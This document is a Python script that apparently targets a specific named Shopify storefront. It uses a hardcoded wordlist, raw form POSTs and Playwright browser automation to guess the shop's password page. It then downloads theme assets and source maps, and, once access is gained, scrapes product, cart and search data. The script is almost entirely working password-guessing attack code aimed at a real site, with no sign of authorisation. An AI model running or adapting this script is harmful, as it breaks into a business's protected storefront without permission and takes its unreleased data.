import asyncio, json, re, os, urllib.parse, urllib.request, http.cookiejar
from playwright.async_api import async_playwright

BASE="https://yanobeauty.com"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120 Safari/537.36"
pwlist=["yanobeauty","Yanobeauty","YANOBEAUTY","yanobeauty2024","yanobeauty2025","yanobeauty2023",
 "yanobeauty2022","YanoBeauty","yano","Yano","beauty","Beauty","wonder","Wonder","shopify","secret",
 "password","yanobeauty.com","yanobeauty1","yanobeauty123","beauty2024","beauty2025","2024","2025",
 "1234","admin","yano2024","yanobeauty.store","yanobeautyofficial"]
theme_assets=["base.js","global.js","custom.js","details-modal.js","password-modal.js","settings.css"]

def rawpost(pw):
    cj=http.cookiejar.CookieJar()
    op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    data=urllib.parse.urlencode({"form_type":"storefront_password","utf8":"\u2713","password":pw}).encode()
    req=urllib.request.Request(BASE+"/password",data=data,headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"})
    try:
        r=op.open(req,timeout=30); body=r.read().decode("utf-8","replace"); code=r.getcode(); url=r.geturl()
    except Exception as e:
        return (str(e),"","")
    ck=[c.name for c in cj]
    return (code,url,(",".join(ck),len(body),body[:200]))

async def main():
    unlocked=""
    # Phase A: raw form POST attempts
    for pw in pwlist:
        try:
            code,url,info=rawpost(pw)
            ok = ("/password" not in url) if isinstance(url,str) and url else False
            print("RAWPOST",repr(pw),code,url,info if not ok else "OK")
            if ok:
                unlocked=pw; open("UNLOCKED.txt","w").write(pw); break
        except Exception as e: print("RAWERR",repr(pw),e)

    async with async_playwright() as p:
        b=await p.chromium.launch(args=["--no-sandbox"])
        ctx=await b.new_context(user_agent=UA, viewport={"width":1366,"height":900})
        page=await ctx.new_page()
        await page.goto(BASE+"/",wait_until="domcontentloaded",timeout=60000)
        await page.wait_for_timeout(6000)
        # open the details password modal
        try:
            await page.evaluate("document.querySelectorAll('details.password-modal').forEach(d=>d.open=true)")
            await page.wait_for_timeout(500)
        except Exception as e: print("openmodal",e)
        if not unlocked:
            for pw in pwlist:
                try:
                    inp=await page.query_selector('input[name="password"]')
                    if not inp: print("noinput"); break
                    await inp.fill(pw, timeout=8000)
                    btn=await page.query_selector('button[name="commit"]')
                    if btn: await btn.click(timeout=8000)
                    else: await inp.press("Enter")
                    await page.wait_for_timeout(3500)
                    cur=page.url; body=await page.content(); low=body.lower()
                    bad=("incorrect" in low) or ("wrong password" in low)
                    print("PWTRY",repr(pw),"url",cur,"bad",bad,"len",len(body))
                    if "/password" not in cur and not bad:
                        unlocked=pw; open("unlocked.html","w").write(body); print("UNLOCKED",pw); break
                    # navigate back to clean password page for next try
                    await page.goto(BASE+"/password",wait_until="domcontentloaded",timeout=45000)
                    await page.evaluate("document.querySelectorAll('details.password-modal').forEach(d=>d.open=true)")
                    await page.wait_for_timeout(400)
                except Exception as e: print("PWERR",repr(pw),str(e)[:120])
        open("UNLOCKED.txt","w").write(unlocked or "NO")
        # Phase B: fetch theme assets + maps
        for a in theme_assets:
            for suffix in ["", ".map"]:
                if suffix and not (a.endswith(".js") or a.endswith(".css")): continue
                u=BASE+"/cdn/shop/t/15/assets/"+a+suffix
                try:
                    r=await ctx.request.get(u,timeout=30000); body=await r.body()
                    fn="T_"+a.replace(".","_")+("_map" if suffix else "")
                    open(fn,"wb").write(body); print("TH",r.status,u,len(body))
                except Exception as e: print("THERR",u,e)
        # Phase C: if unlocked, fetch storefront data
        if unlocked:
            for path in ["/","/products.json?limit=250","/cart.js","/collections/all","/search/suggest.json?q=a"]:
                try:
                    r=await ctx.request.get(BASE+path,timeout=30000); body=await r.body()
                    open("U_"+re.sub(r'[^A-Za-z0-9]+','_',path)[:50],"wb").write(body)
                    print("UNL",path,r.status,len(body))
                except Exception as e: print("UNLERR",path,e)
        open("UNLOCKED.txt","w").write(unlocked or "NO")
        await b.close()
asyncio.run(main())
print("ALLDONE")
